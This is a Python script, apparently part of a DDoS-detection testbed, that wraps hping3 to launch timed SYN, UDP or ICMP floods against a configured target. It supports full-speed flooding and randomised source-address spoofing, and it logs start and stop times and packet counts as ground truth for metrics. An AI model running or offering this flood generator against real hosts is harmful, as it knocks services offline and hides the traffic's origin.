"""
Attack generator.

Wraps hping3. Waits for the shared start time, floods the target for the configured duration,
then stops the attack and records the true start and stop times along with the number of
packets sent. Times reported here are ground truth for later metrics.
"""

import ctypes
import json
import re
import signal
import subprocess
import sys
import time

PR_SET_PDEATHSIG = 1


class Stopped(Exception):
    """Raised when the runner asks this process to stop (SIGTERM)."""


def _on_term(signum, frame):
    raise Stopped()


def _die_with_parent():
    """Runs in hping3 before it starts to prevent it from outliving the wrapper."""
    ctypes.CDLL("libc.so.6", use_errno=True).prctl(PR_SET_PDEATHSIG, signal.SIGINT)


KINDS = {
    "syn": lambda port: ["-S", "-p", str(port)],
    "udp": lambda port: ["--udp", "-p", str(port)],
    "icmp": lambda port: ["--icmp"],
}


def build_command(cfg: dict) -> list[str]:
    cmd = ["hping3", "-q", *KINDS[cfg["kind"]](cfg["port"])]
    if cfg["rate"] > 0:
        cmd += ["-i", f"u{max(int(1_000_000 / cfg['rate']), 1)}"]
    else:
        cmd += ["--flood"]
    if cfg["spoof"]:
        cmd += ["--rand-source"]
    return [*cmd, cfg["target"]]


def main(config_path: str):
    with open(config_path) as f:
        cfg = json.load(f)
    log = open(cfg["log"], "a", buffering=1)
    cmd = build_command(cfg)

    def write(entry: dict):
        log.write(json.dumps({"host": cfg["host"], **entry}) + "\n")

    signal.signal(signal.SIGTERM, _on_term)
    try:
        delay = cfg["start_at"] - time.time()
        if delay > 0:
            time.sleep(delay)
    except Stopped:
        log.close()
        return

    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True,
                            preexec_fn=_die_with_parent)
    write({"event": "start", "t": time.time(), "target": cfg["target"], "kind": cfg["kind"],
           "rate": cfg["rate"], "spoof": cfg["spoof"], "cmd": cmd})

    stopped_early = interrupted = False
    try:
        proc.wait(timeout=cfg["duration"])
        stopped_early = True
    except (subprocess.TimeoutExpired, Stopped) as e:
        interrupted = isinstance(e, Stopped)
        proc.send_signal(signal.SIGINT)
    signal.signal(signal.SIGTERM, signal.SIG_IGN)
    stop = time.time()
    try:
        output, _ = proc.communicate(timeout=5)
    except subprocess.TimeoutExpired:
        proc.kill()
        output, _ = proc.communicate()

    sent = re.search(r"(\d+) packets transmitted", output or "")
    write({"event": "stop", "t": stop, "sent": int(sent.group(1)) if sent else None,
           "exit_code": proc.returncode, "stopped_early": stopped_early, "interrupted": interrupted,
           "output": (output or "").strip()[-500:] if stopped_early else None})
    log.close()


if __name__ == "__main__":
    main(sys.argv[1])
